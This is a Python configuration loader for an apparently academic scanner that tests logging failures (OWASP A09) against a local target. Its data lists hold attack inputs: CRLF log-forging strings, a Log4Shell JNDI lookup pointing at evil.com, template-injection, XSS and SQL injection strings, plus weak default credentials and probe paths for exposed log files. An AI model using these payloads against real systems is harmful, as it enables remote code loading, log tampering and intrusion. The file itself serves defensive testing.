"""
config_loader.py — Configuration pour Logging-Lab (A09:2025)
Charge config.yaml + variables d'environnement.
"""
from __future__ import annotations

import os
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

import yaml
from dotenv import load_dotenv


# ─────────────────────────────────────────────
# DATACLASSES DE CONFIGURATION
# ─────────────────────────────────────────────

@dataclass
class TargetConfig:
    base_url:    str  = "http://localhost:3000"
    ip_address:  str  = "127.0.0.1"
    timeout:     int  = 10
    max_retries: int  = 3
    verify_ssl:  bool = False


@dataclass
class ScanConfig:
    delay_between_requests: float = 0.1
    max_concurrent:         int   = 5
    user_agent:             str   = "Logging-Lab-Scanner/1.0 (Academic Research)"
    default_credentials: list[dict] = field(default_factory=lambda: [
        {"username": "alice",   "password": "password123"},
        {"username": "bob",     "password": "password123"},
        {"username": "admin",   "password": "admin123"},
    ])
    # Credentials invalides pour tester les logs d'échec
    invalid_credentials: list[dict] = field(default_factory=lambda: [
        {"username": "alice",        "password": "wrongpass"},
        {"username": "admin",        "password": "wrongpass"},
        {"username": "root",         "password": "root"},
        {"username": "administrator","password": "admin"},
        {"username": "'OR'1'='1",    "password": "sqli_test"},
    ])


@dataclass
class ModulesConfig:
    # Module Log Injection (CWE-117)
    log_injection_endpoints: list[str] = field(default_factory=lambda: [
        "/api/auth/login",
        "/api/user/update",
        "/api/search",
        "/api/feedback",
        "/api/contact",
        "/api/comment",
    ])
    log_injection_payloads: list[str] = field(default_factory=lambda: [
        "\n[CRITICAL] Fake log entry injected",
        "\r\n[ERROR] System compromised by attacker",
        "%0a%0d[ADMIN] Password reset for all users",
        "\n[2024-01-01 00:00:00] [INFO] user admin logged in successfully",
        "test\n[FATAL] Database connection string: postgres://admin:password@db/prod",
        "${jndi:ldap://evil.com/exploit}",  # Log4Shell pattern
        "{{7*7}}",  # Template injection in logs
        "\x00[NULL_BYTE_INJECTION]",
        "<script>alert('xss_in_logs')</script>",
    ])

    # Module Sensitive Data in Logs (CWE-532)
    sensitive_data_endpoints: list[str] = field(default_factory=lambda: [
        "/api/auth/login",
        "/api/auth/register",
        "/api/user/update",
        "/api/payment/process",
        "/api/password/change",
        "/api/password/reset",
    ])
    sensitive_log_endpoints: list[str] = field(default_factory=lambda: [
        "/logs",
        "/api/logs",
        "/admin/logs",
        "/api/admin/logs",
        "/debug/logs",
        "/actuator/logfile",
        "/log",
        "/api/debug",
        "/error/logs",
    ])
    pii_field_names: list[str] = field(default_factory=lambda: [
        "password", "passwd", "pwd",
        "credit_card", "card_number", "cvv", "ssn",
        "social_security", "passport", "token",
        "api_key", "secret", "private_key",
        "account_number", "routing_number",
    ])

    # Module Insufficient Logging (CWE-778)
    security_events_to_verify: list[dict] = field(default_factory=lambda: [
        {"name": "failed_login",    "endpoint": "/api/auth/login",           "method": "POST"},
        {"name": "account_lockout", "endpoint": "/api/auth/login",           "method": "POST"},
        {"name": "admin_access",    "endpoint": "/api/admin/users",          "method": "GET"},
        {"name": "password_change", "endpoint": "/api/password/change",      "method": "POST"},
        {"name": "data_export",     "endpoint": "/api/admin/export",         "method": "GET"},
        {"name": "user_delete",     "endpoint": "/api/admin/users/1",        "method": "DELETE"},
        {"name": "privilege_change","endpoint": "/api/admin/users/1/role",   "method": "PUT"},
        {"name": "config_change",   "endpoint": "/api/admin/config",         "method": "PUT"},
    ])

    # Module Alert Threshold (brute force, scanning)
    brute_force_attempts:      int = 20   # Nb de tentatives avant alerte attendue
    brute_force_window_seconds: int = 30  # Fenêtre de temps
    alert_check_endpoints: list[str] = field(default_factory=lambda: [
        "/api/auth/login",
        "/api/password/reset",
        "/api/user",
    ])

    # Module Audit Trail
    audit_endpoints: list[str] = field(default_factory=lambda: [
        "/api/audit",
        "/api/audit-log",
        "/api/admin/audit",
        "/api/events",
        "/api/history",
        "/api/activity",
    ])
    critical_actions_for_audit: list[dict] = field(default_factory=lambda: [
        {"action": "user_created",  "endpoint": "/api/auth/register",       "method": "POST"},
        {"action": "user_deleted",  "endpoint": "/api/admin/users/1",       "method": "DELETE"},
        {"action": "transfer",      "endpoint": "/api/transfer",            "method": "POST"},
        {"action": "role_changed",  "endpoint": "/api/admin/users/1/role",  "method": "PUT"},
        {"action": "config_changed","endpoint": "/api/admin/config",        "method": "PUT"},
    ])

    # Module Log Exposure
    log_exposure_paths: list[str] = field(default_factory=lambda: [
        "/logs",
        "/log",
        "/logs/app.log",
        "/logs/error.log",
        "/logs/access.log",
        "/logs/debug.log",
        "/api/logs",
        "/api/debug",
        "/api/admin/logs",
        "/actuator/logfile",
        "/actuator/httptrace",
        "/debug/logs",
        "/error",
        "/app.log",
        "/application.log",
        "/server.log",
        "/access.log",
        "/error.log",
        "/nginx.log",
        "/.logs",
        "/tmp/app.log",
        "/var/log/app.log",
    ])

    # Module Honeytokens
    honeytoken_endpoints: list[str] = field(default_factory=lambda: [
        "/api/admin/secret",
        "/api/internal/config",
        "/api/private/keys",
        "/api/debug/credentials",
    ])


@dataclass
class OutputConfig:
    results_dir: str  = "results"
    log_file:    str  = "logs/engine.log"
    json_output: bool = False
    log_level:   str  = "INFO"


@dataclass
class BackendConfig:
    enabled:   bool         = False
    base_url:  str          = "http://localhost:8000"
    api_token: str          = ""
    scan_id:   Optional[str] = None


@dataclass
class EngineConfig:
    target:  TargetConfig  = field(default_factory=TargetConfig)
    scan:    ScanConfig    = field(default_factory=ScanConfig)
    modules: ModulesConfig = field(default_factory=ModulesConfig)
    output:  OutputConfig  = field(default_factory=OutputConfig)
    backend: BackendConfig = field(default_factory=BackendConfig)


# ─────────────────────────────────────────────
# LOADER
# ─────────────────────────────────────────────

_CONFIG_CACHE: Optional[EngineConfig] = None


def load_config(
    config_path:  str  = "config/config.yaml",
    env_path:     str  = ".env",
    force_reload: bool = False,
) -> EngineConfig:
    global _CONFIG_CACHE
    if _CONFIG_CACHE and not force_reload:
        return _CONFIG_CACHE

    if Path(env_path).exists():
        load_dotenv(env_path)

    raw: dict = {}
    if Path(config_path).exists():
        with open(config_path, "r", encoding="utf-8") as f:
            raw = yaml.safe_load(f) or {}

    config = EngineConfig(
        target=TargetConfig(
            base_url=raw.get("target", {}).get("base_url", "http://localhost:3000"),
            ip_address=raw.get("target", {}).get("ip_address", "127.0.0.1"),
            timeout=raw.get("target", {}).get("timeout", 10),
            max_retries=raw.get("target", {}).get("max_retries", 3),
            verify_ssl=raw.get("target", {}).get("verify_ssl", False),
        ),
        scan=ScanConfig(
            delay_between_requests=raw.get("scan", {}).get("delay_between_requests", 0.1),
            max_concurrent=raw.get("scan", {}).get("max_concurrent", 5),
            user_agent=raw.get("scan", {}).get("user_agent", "Logging-Lab-Scanner/1.0"),
            default_credentials=raw.get("scan", {}).get(
                "default_credentials", ScanConfig().default_credentials),
            invalid_credentials=raw.get("scan", {}).get(
                "invalid_credentials", ScanConfig().invalid_credentials),
        ),
        modules=ModulesConfig(**{
            k: v for k, v in raw.get("modules", {}).items()
            if hasattr(ModulesConfig, k)
        }) if raw.get("modules") else ModulesConfig(),
        output=OutputConfig(
            results_dir=raw.get("output", {}).get("results_dir", "results"),
            log_file=raw.get("output", {}).get("log_file", "logs/engine.log"),
            json_output=raw.get("output", {}).get("json_output", False),
            log_level=raw.get("output", {}).get("log_level", "INFO"),
        ),
        backend=BackendConfig(
            enabled=raw.get("backend", {}).get("enabled", False),
            base_url=raw.get("backend", {}).get("base_url", "http://localhost:8000"),
            api_token=raw.get("backend", {}).get("api_token", ""),
        ),
    )

    # Surcharges env
    if os.getenv("TARGET_URL"):    config.target.base_url    = os.environ["TARGET_URL"]
    if os.getenv("LOG_LEVEL"):     config.output.log_level   = os.environ["LOG_LEVEL"]
    if os.getenv("BACKEND_URL"):   config.backend.base_url   = os.environ["BACKEND_URL"]
    if os.getenv("BACKEND_TOKEN"): config.backend.api_token  = os.environ["BACKEND_TOKEN"]

    _CONFIG_CACHE = config
    return config
